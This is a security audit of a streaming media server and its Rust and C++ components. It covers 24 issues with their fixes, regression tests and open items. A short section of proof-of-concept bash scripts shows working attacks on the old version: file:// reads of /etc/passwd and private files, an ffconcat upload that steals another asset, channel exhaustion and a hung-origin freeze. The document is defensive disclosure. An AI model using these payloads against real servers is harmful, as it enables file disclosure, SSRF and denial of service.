# Security, stability and performance audit

- **Date:** 2026-12-27
- **Code before the fixes:** commit `a74db01`
- **Scope:** C++ core and transport, C ABI, Rust bindings, `services/ott-origin`, `services/edge-hub`

The audit found 24 issues, listed below. All are fixed in the commit that adds this file, except where [Still open](#5-still-open) says otherwise.

1. [Issues and their impact](#1-issues-and-their-impact)
2. [Proofs of concept](#2-proofs-of-concept)
3. [Regression tests](#3-regression-tests)
4. [Fix threads](#4-fix-threads)
5. [Still open](#5-still-open)
6. [Behaviour changes](#6-behaviour-changes)

**Evidence** says how we know the issue was real:

- **Reproduced:** it was triggered on `a74db01`, by a script or by a regression test that fails there.
- **Code review:** found by reading the code. It was not triggered on the old version, so the impact is what the code allows.

## 1. Issues and their impact

"Client" means anyone who could reach the HTTP port. The old API had no authentication.

### Critical and high

| ID | Issue | Impact before the fix | Evidence |
|---|---|---|---|
| A-01 | `/mint` and EPG entries opened any `file://` path | A client could stream any MP4 the server process could read. Error messages also revealed whether any path on the machine exists. | Reproduced |
| A-02 | `/mint` and EPG entries connected to any `http://` address (SSRF) | A client could make the server send requests to services only it can reach, such as localhost, the private network or cloud metadata. | Reproduced |
| A-03 | ffmpeg accepted playlist formats as uploads | A 37-byte `ffconcat` text file naming another file in the storage directory became a new asset with that file's video. | Reproduced |
| A-04 | A slow asset origin blocked the whole server | If one origin accepted a connection and never replied, playback on unrelated channels stopped answering. | Reproduced |
| A-05 | One viewer that stopped reading starved its channel | 217 of 300 published frames were lost for **every** viewer of that channel. | Reproduced |
| A-06 | No access control on management routes | Any client could upload, mint, ingest and change schedules. Any website open in an operator's browser could send the same commands to a server on localhost. | Reproduced |
| A-07 | No limit on channels, and any channel id accepted | A client could create channels without end, each with its own media cache, until memory ran out. Ids could contain `/` and newlines. | Reproduced (200 of 200 created) |

### Medium

| ID | Issue | Impact before the fix | Evidence |
|---|---|---|---|
| A-08 | Wrong codecs in the VOD `master.m3u8` | AV1 was announced as H.264, AC-3 as AAC, and all HEVC as one fixed profile. Players could reject a playable file or choose the wrong decoder. | Reproduced |
| A-09 | Asset list kept only in memory | Every uploaded asset returned 404 after a restart, although its file was still on disk. | Reproduced |
| A-10 | Failed uploads stayed on disk | Each rejected file remained in storage, so repeated bad uploads could fill the disk. | Reproduced |
| A-11 | No deadline for request headers and no connection limit | A client could hold connections open at almost no cost (Slowloris). One was still open after 36 s. | Reproduced |
| A-12 | Shutdown waited for live viewers, and `SIGTERM` was not handled | With one viewer connected, Ctrl-C had not stopped the server after 12 s. `SIGTERM`, used by systemd, Docker and Kubernetes, ended it without a clean shutdown (code review). | Reproduced (Ctrl-C) |
| A-13 | MoQ viewers who left kept their slot | On a quiet channel, a departed viewer still counted against `--max-clients`, so new viewers were refused. `edge-hub` had the same loop (code review). | Reproduced |
| A-14 | MoQ viewers could create channels | Any viewer could allocate channels by asking for made-up names (see A-07). | Reproduced |
| A-15 | Unlimited stalled GOP streams per MoQ viewer | A viewer that did not read had 40 of 40 GOPs held for it in server memory. | Reproduced |
| A-16 | Shedding broke video for slow viewers | Single P-frames were dropped and later ones still sent. Those cannot be decoded correctly, so slow viewers saw corruption until the next keyframe. | Reproduced |
| A-17 | A late FEC packet discarded the current group | One reordered packet from the previous group erased the shards collected so far, so recoverable media was lost. | Reproduced |
| A-18 | No limits on work caused by files and origins | Very large ranges, `moov` boxes or sample tables, and long ffmpeg runs, could use up memory or CPU or block other uploads. | Code review |
| A-19 | Temporary TLS key directory was predictable | The path used only the process id and a counter, and an existing directory was accepted. Another local user could prepare it and interfere with the private key. | Code review |

### Low

| ID | Issue | Impact before the fix | Evidence |
|---|---|---|---|
| A-20 | A chunk could be delivered twice | A viewer who joined with history at the moment a chunk was published received it twice. | Reproduced |
| A-21 | A `NaN` playback rate was stored | A rate sent over the network appeared as `NaN` in telemetry. No crash was found. | Reproduced |
| A-22 | MoQ viewers in `ott-origin` could send rate and seek commands to the shared engine | Dormant: the server never put the engine in the playing state, so only the reported rate changed. In a playing engine, one viewer switched the channel to `ScrubBackward`. | Reproduced |

### Performance

| ID | Issue | Impact before the fix | Evidence |
|---|---|---|---|
| A-23 | Slow CRC-32C and FEC arithmetic | CRC-32C ran at 98 MB/s and is computed for every frame. FEC encoding ran at 260 MB/s. | Measured |
| A-24 | Repeated work per viewer | Live playlists were rendered again, and live segments copied again, for every viewer. Every byte-range read opened a new connection. | Code review |

## 2. Proofs of concept

These scripts work against `a74db01` and fail against the fixed version. Run them only against your own test server. They need `bash`, `curl`, `python3` and `ffmpeg`. Start with the setup block in an empty directory, with `BIN` set to the `ott-origin` binary under test:

```bash
# poc: setup
BASE=http://127.0.0.1:18080
"$BIN" serve --bind 127.0.0.1:18080 --storage-dir "$PWD/storage" --cache-mib 8 >server.log 2>&1 &
SERVER=$!
sleep 1
JSON='Content-Type: application/json'
ffmpeg -y -loglevel error -f lavfi -i testsrc=duration=2:size=320x240:rate=15 \
  -f lavfi -i sine=duration=2:sample_rate=48000 -c:v libx264 -g 15 -c:a aac private.mp4
```

### A-01: read a file outside the storage directory

```bash
# poc: A-01
curl -s -o /dev/null -w 'mint: HTTP %{http_code}\n' -H "$JSON" \
  -d "{\"url\":\"file://$PWD/private.mp4\"}" $BASE/v1/channels/a/mint
curl -s -m 5 "$BASE/v1/channels/a/stream?limit=5&offset_ms=-30000" | wc -c
for f in /etc/passwd /etc/does-not-exist; do
  curl -s -H "$JSON" -d "{\"url\":\"file://$f\"}" $BASE/v1/channels/a/mint; echo
done
```

```text
# before
mint: HTTP 200
1313
{"error":"truncated MP4 box or table: box extends beyond parent container"}
{"error":"failed to stat local asset /etc/does-not-exist"}

# after
mint: HTTP 502
0
{"error":"local asset not found in the storage directory"}
{"error":"local asset not found in the storage directory"}
```

The number after the `mint` line is the count of media bytes received.

### A-03: steal another asset with a text file

```bash
# poc: A-03
cp private.mp4 storage/victim.mp4     # stands for another user's asset
printf 'ffconcat version 1.0\nfile victim.mp4\n' > evil.txt
ID=$(curl -s --data-binary @evil.txt "$BASE/v1/uploads?normalize=true" |
  python3 -c 'import json,sys; print(json.load(sys.stdin)["asset_id"])')
sleep 4
curl -s $BASE/v1/uploads/$ID | python3 -c '
import json, sys
r = json.load(sys.stdin)
print("Ready, %d bytes" % r["size_bytes"] if r["status"] == "Ready" else "Failed")'
```

```text
# before
Ready, 65937 bytes

# after
Failed
```

The same attack with an `.m3u8` file failed on both versions with ffmpeg 6.1.

### A-07: create channels without limit

```bash
# poc: A-07
for i in $(seq 200); do
  curl -s -o /dev/null -w '%{http_code}\n' -H "$JSON" -d "{\"channel_id\":\"c$i\"}" $BASE/v1/channels
done | sort | uniq -c
```

```text
# before
    200 201

# after
     63 201
    137 429
```

The new limit is 64 channels. One already existed in this run.

### A-04: freeze every channel with one silent origin

```bash
# poc: A-04
python3 -c '
import socket, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", 18099)); s.listen(); time.sleep(12)' &   # accepts, never answers
sleep 0.5
curl -s -o /dev/null -X PUT -H "$JSON" $BASE/v1/channels/h/epg \
  -d '[{"program_id":"p","title":"t","asset_url":"http://127.0.0.1:18099/a.mp4","start_gop":0}]'
curl -s -m 10 -o /dev/null -X POST $BASE/v1/channels/h/epg/step & sleep 0.3
curl -s -m 10 -o /dev/null $BASE/v1/channels & sleep 0.3
curl -s -m 10 -o /dev/null -H "$JSON" -d '{"channel_id":"z"}' $BASE/v1/channels & sleep 0.3
curl -s -m 4 -o /dev/null -w 'other channel: HTTP %{http_code} after %{time_total}s\n' \
  $BASE/v1/channels/other/hls/master.m3u8
```

```text
# before
other channel: HTTP 000 after 4.002570s

# after
other channel: HTTP 404 after 0.000967s
```

`000` means no answer. `404` is correct here, because the channel `other` does not exist. The new version refuses the private origin address at once (A-02). The regression test repeats the attack with private origins allowed, so that the timeouts and locking are tested too.

### A-12: shutdown blocked by one viewer

```bash
# poc: A-12
kill -9 $SERVER; sleep 0.5
"$BIN" serve --bind 127.0.0.1:18080 --storage-dir "$PWD/storage" >server.log 2>&1 &
SERVER=$!
sleep 1
curl -s -o /dev/null -H "$JSON" -d '{"channel_id":"tv"}' $BASE/v1/channels
curl -s -m 20 -o /dev/null $BASE/v1/channels/tv/stream & sleep 0.5
python3 -c 'import os, signal, sys; os.kill(int(sys.argv[1]), signal.SIGINT)' $SERVER
for i in $(seq 12); do sleep 1; kill -0 $SERVER 2>/dev/null || break; done
kill -0 $SERVER 2>/dev/null && echo "still running after ${i}s" || echo "stopped after ${i}s"
```

```text
# before
still running after 12s

# after
stopped after 8s
```

### Other results

A longer script, not included here, ran the remaining checks against release builds of both versions:

| ID | Check | Before | After |
|---|---|---|---|
| A-02 | Mint from a service on `127.0.0.1` | Server connected to it | No connection made |
| A-05 | 300 frames published, one viewer not reading | 217 lost | 0 lost |
| A-06 | Schedule change sent with `Origin: https://evil.example` | HTTP 200 | HTTP 403 |
| A-07 | Channel id `a/../b\n` | HTTP 201 | HTTP 400 |
| A-08 | HEVC + AC-3 upload | `hvc1.1.6.L93.B0,mp4a.40.2` | `hvc1.4.10.L60.9E.8,ac-3` |
| A-08 | AV1 + AAC upload | `avc1.42e01e,mp4a.40.2` | `av01.0.00M.08,mp4a.40.2` |
| A-09 | Asset segment before and after a restart | HTTP 200, then 404 | HTTP 200, then 200 |
| A-10 | Files left by a junk upload | 1 | 0 |
| A-11 | Connection with unfinished headers | Open after 36 s | Closed after 30 s |
| A-12 | Ctrl-C with a live viewer | Running after 12 s | Exits after 8 s |

The same kind of probe against the old MoQ server, compiled as a test:

```text
viewer created channel: true                                      (A-14)
second viewer admitted 500 ms after the first left: false         (A-13)
stalled GOP streams held: 40, reset: 0                            (A-15)
as shipped, after rate -4: Prebuffering rate -4                   (A-22)
playing engine, after rate -4: PlayForward -> ScrubBackward       (A-22)
```

## 3. Regression tests

### C++ tests that fail on the old code

These cases were compiled against the sources of `a74db01`. Each one stopped at the assertion shown:

| ID | Test | Failed assertion on the old code |
|---|---|---|
| A-16 | `test_shedding_never_breaks_a_gop` | `gop_ok && rx.chunk_index() == expected_next` |
| A-17 | Case 2b in `test_transport_fec.cpp` | `complete && out_len == chunk.size()` |
| A-20 | `test_seeded_chunk_is_not_duplicated` | `router.try_pop_next(cid, &rx) == ErrorCode::WouldBlock` |
| A-21 | Case 6b in `test_stream_fsm.cpp` | `std::isfinite(fsm.telemetry().requested_rate)` |

Sample for A-17. Packet 5 of group 1 arrives in the middle of group 2:

```cpp
const std::pair<uint8_t*, size_t> arrival[] = {
    { g1.data(), 0u }, { g2.data(), 0u }, { g2.data(), 1u }, { g2.data(), 2u },
    { g1.data(), 5u }, { g2.data(), 4u } };
for (const auto& [buf, idx] : arrival) {
    assert(!complete);
    assert(rx->ingest_packet(buf + idx * 256u, len, out.data(), out.size(), &out_len, &complete) ==
           ErrorCode::Ok);
}
assert(complete && out_len == chunk.size());
```

### Rust tests: `services/ott-origin/tests/hardening.rs`

These use the new configuration API, so they do not compile against the old code. The attacks they repeat were reproduced there separately, as listed in section 2.

| Test | Covers |
|---|---|
| `clients_cannot_open_local_files_or_internal_services` | A-01, A-02 |
| `uploaded_playlists_cannot_pull_in_other_files` | A-03, A-10 |
| `a_hung_origin_does_not_freeze_the_server` | A-04 |
| `one_stalled_viewer_does_not_starve_the_channel` | A-05 |
| `token_protects_management_but_not_playback` | A-06 |
| `web_pages_cannot_command_a_local_server_and_channels_are_bounded` | A-06, A-07 |
| `master_playlist_advertises_real_codecs_and_peak_bandwidth` | A-08 |
| `assets_survive_a_restart_and_can_be_deleted` | A-09 |
| `shutdown_and_slow_headers_have_deadlines` | A-11, A-12 |
| `moq_viewers_leave_cleanly_and_cannot_create_or_control_channels` | A-13, A-14, A-15, A-22 |

Sample for A-05:

```rust
// Asks for the stream, then never reads it.
let mut stalled = TcpStream::connect(addr).await.unwrap();
stalled
    .write_all(b"GET /v1/channels/tv/stream HTTP/1.1\r\nHost: x\r\n\r\n")
    .await
    .unwrap();
sleep(Duration::from_millis(200)).await;

let wire: Vec<u8> = (0..400).flat_map(|i| frame(i, 50_000)).collect(); // 5x the cache.
let r = call(addr, Method::POST, "/v1/channels/tv/ingest", &[], wire).await;
assert_eq!(r.json()["arena_drops"], 0);
```

There is no dedicated regression test for A-18, A-19 and A-24, or for the `edge-hub` changes. The existing suites and the `edge-hub` benchmark pass with them.

### Results on the fixed version

| Check | Result |
|---|---|
| C++ tests: release, embedded, ASan + UBSan, TSan | 15 of 15 in each build |
| Rust workspace tests | 48 of 48 |
| Python binding test | Passed |
| Miri ownership tests | 3 of 3 |
| Six fuzzers, 60 to 75 s each | About 22.6 million runs, no crash |
| `edge-hub bench`, 28 clients | Passed twice, 0 corrupted frames |
| `cargo audit`, 162 dependencies | No known advisories |

To run them again:

```bash
cargo test --locked --workspace                     # needs ffmpeg with libx264 and libx265
cmake --preset release && cmake --build --preset release && ctest --preset release
```

## 4. Fix threads

Each thread goes from cause, to fix, to how the fix was checked. Paths starting with `src/` are in `services/ott-origin/`.

### A-01 and A-02: files and internal services
- **Cause:** `JitChunkMinter` opened whatever URL it was given.
- **Fix:** new `src/source_policy.rs`. File paths are resolved, including symlinks and `..`, and must be inside the storage directory. All refusals give the same message. Host names are resolved once, non-public addresses are removed, and the server connects to exactly the addresses it checked, which prevents DNS rebinding. IPv4 addresses hidden in IPv6 are recognised. `--allow-private-origins` permits private networks, but never link-local ones.
- **Checked:** PoC A-01, the hardening test, and unit tests over 20 addresses, a symlink and `..`.

### A-03: ffmpeg reads other files
- **Cause:** ffmpeg detected the format of uploads itself, including formats that refer to other files.
- **Fix:** `src/upload.rs` allows only self-contained formats and the `file` protocol, for both `ffmpeg` and `ffprobe`.
- **Checked:** PoC A-03. A real MP4 still converts, as the same test confirms.

### A-04: silent origin
- **Cause:** a chain of locks. The EPG step held the playout lock during network access. `list_channels` held the channel map while waiting for that lock. A queued writer then blocked every reader of the map. The origin requests had no timeout.
- **Fix:** `src/channel_hub.rs` copies the channel list before inspecting it and never waits for the playout lock to report status. `src/jit_minter.rs` limits connecting to 5 s and each request to 15 s. `src/api.rs` limits a whole EPG step to 20 s.
- **Checked:** the hardening test, with private origins allowed and a server that never replies.

### A-05: viewer that stops reading
- **Cause:** chunks queued for that viewer kept old GOPs pinned, so the ring buffer had no space for new media.
- **Fix:** when the buffer is pinned, `abi/streamcore_abi.cpp` takes queued chunks back, oldest GOP first, and tries again (`FanoutRouter::release_gops_through`). `/stream` disconnects a viewer that accepts nothing for 5 s.
- **Checked:** 0 of 300 frames lost, the hardening test, and `test_release_gops_unpins_arena`.

### A-06: access control
- **Cause:** all routes were in one router with no checks.
- **Fix:** `src/api.rs` separates playback from management. With `SC_API_TOKEN` set, management needs `Authorization: Bearer <token>`. Without it, requests from other websites are refused and the server warns when it listens on a public address.
- **Checked:** two hardening tests.
- **Note:** without a token, management is still open to any non-browser client that can connect.

### A-07 and A-14: unlimited channels
- **Cause:** the channel map had no limit, and any request or MoQ viewer could add to it.
- **Fix:** `--max-channels` (default 64), ids limited to 1–128 characters of `A-Z a-z 0-9 . _ -`, and `DELETE /v1/channels/{id}`. MoQ viewers can only join existing channels and the default channel.
- **Checked:** PoC A-07 and two hardening tests.

### A-08: wrong codecs
- **Cause:** `src/cmaf.rs` guessed. It returned one fixed string for HEVC, an H.264 string for anything unknown, and AAC for all audio.
- **Fix:** the guessing functions are gone. The playlist uses `manifest::codec_string`, as the DASH manifest already did, and leaves `CODECS` out if a codec is unknown. `BANDWIDTH` now covers the heaviest segment.
- **Checked:** the hardening test compares both values with the real file and segments.

### A-09 and A-10: storage
- **Cause:** asset records existed only in memory, and the final file was not cleaned up when indexing failed.
- **Fix:** `src/upload.rs` writes `{id}.asset.json` with an atomic rename and loads the records at startup. The file is deleted unless every step succeeds. `DELETE /v1/assets/{id}` is new. Partial uploads older than 24 hours are removed at startup.
- **Checked:** two hardening tests, including the exact list of files left on disk.

### A-11 and A-12: connections and shutdown
- **Cause:** the default server had no header deadline or connection limit, and its graceful shutdown waited for endless responses.
- **Fix:** new `src/server.rs` with a 30 s header deadline, `--max-connections` (default 8192), `TCP_NODELAY`, `SIGTERM` handling, and an 8 s limit on shutdown.
- **Checked:** the hardening test, plus the before and after measurements.

### A-13, A-15 and A-22: MoQ viewers
- **Cause:** the send loop only noticed a closed connection when the next chunk arrived. Every GOP had its own task with no limit. Control messages went straight to the shared engine.
- **Fix:** `src/moq_server.rs` watches for closed connections, keeps at most 8 unfinished GOP streams per track and resets the oldest, skips the rest of a GOP after losing a reference frame, and ignores rate and seek commands. Hello must arrive within 10 s. `edge-hub` also detects closed connections and has hello and stall deadlines.
- **Checked:** the hardening test. While writing this document, its rate check was found to use an engine that was not playing, so it would have passed on the old code. The test now uses a playing engine.

### A-16 and A-20: delivery to slow and new viewers
- **Cause:** the router dropped single frames without regard to which frames depend on them, and did not remember which chunks came from history.
- **Fix:** `transport/router/fanout_router.cpp` drops B-frames first and then whole GOPs, and records the last chunk taken from history.
- **Checked:** both tests fail on the old code and pass now.

### A-17: reordered FEC packets
- **Cause:** any packet with a different group id reset the receiver.
- **Fix:** `transport/multicast/rs_fec.cpp` ignores packets from the previous 64 groups. A larger step back still counts as a sender restart. Packets that disagree on the original length are rejected.
- **Checked:** case 2b fails on the old code and passes now.

### A-18: resource limits
- **Fix:**
  - **Reads:** at most 128 MiB per read and per GOP.
  - **MP4 parsing:** at most 4,096 top-level boxes, done outside the network threads.
  - **Index cache:** bounded by entries and samples.
  - **Segments:** all segment requests share a 512 MiB memory budget.
  - **Uploads:** 16 at a time, with a 30 s idle limit. Indexing and transcoding use separate queues. `ffprobe` may run for 30 s and `ffmpeg` for 2 hours.
- **Checked:** existing suites and the two MP4 fuzzers. The limits have no tests of their own.

### A-19: TLS key directory
- **Fix:** `tls.rs` in both services uses a random name, requires the directory to be new, and creates it with mode 0700.
- **Checked:** existing TLS and MoQ tests.

### A-21: `NaN` rate
- **Cause:** `NaN` compares false with both limits, so `clamp_f` returned it unchanged.
- **Fix:** `core/fsm/stream_fsm.cpp` handles `NaN` explicitly.
- **Checked:** case 6b fails on the old code and passes now.

### A-23: checksum and FEC speed
- **Fix:** hardware instructions where the CPU has them, with table-based versions otherwise, in C++. The Rust CRC-32C has the same change.
- **Checked:** in C++, CRC-32C went from 98 to about 8,700 MB/s, and FEC encoding (16 data + 4 parity shards) from 260 to 2,465 MB/s. CRC results match the bit-by-bit definition in C++ and Rust. FEC output is byte-identical to the old code. Rust speed was not measured.

### A-24: repeated work
- **Fix:** each live playlist is rendered once per update and shared. Live segments are sent from shared buffers. Connections to origins are reused.
- **Checked:** existing suites. The gain was not measured.

## 5. Still open

- **`edge-hub` has no access control.** Viewers can still send rate and seek commands to the shared engine. Do not expose it to an untrusted network.
- **`edge-hub` audio can wait for video.** A stalled video stream can delay that viewer's audio for up to 5 s, after which the viewer is disconnected.
- **`ott-origin` has no HTTPS and no per-client rate limit.** Put a reverse proxy in front of it, otherwise the API token travels unencrypted.
- **A broken asset blocks its channel's schedule.** The EPG does not skip it.
- **Channels and schedules are lost on restart.** Only assets are stored.

## 6. Behaviour changes

- `http://` origins on private or loopback addresses need `--allow-private-origins`. This includes a local HTTPS sidecar.
- `file://` URLs must be inside `--storage-dir`.
- `GET /v1/assets` returns an empty `index_summary.gops`. Use `GET /v1/uploads/{id}` for the full table.
- `--max-channels` (default 64) returns `429` when reached.
- Rate and seek commands from MoQ viewers of `ott-origin` are ignored.

Setup and the new options are described in `docs/01-architecture-and-reference.md` and `docs/04-deployment-cookbook.md`.
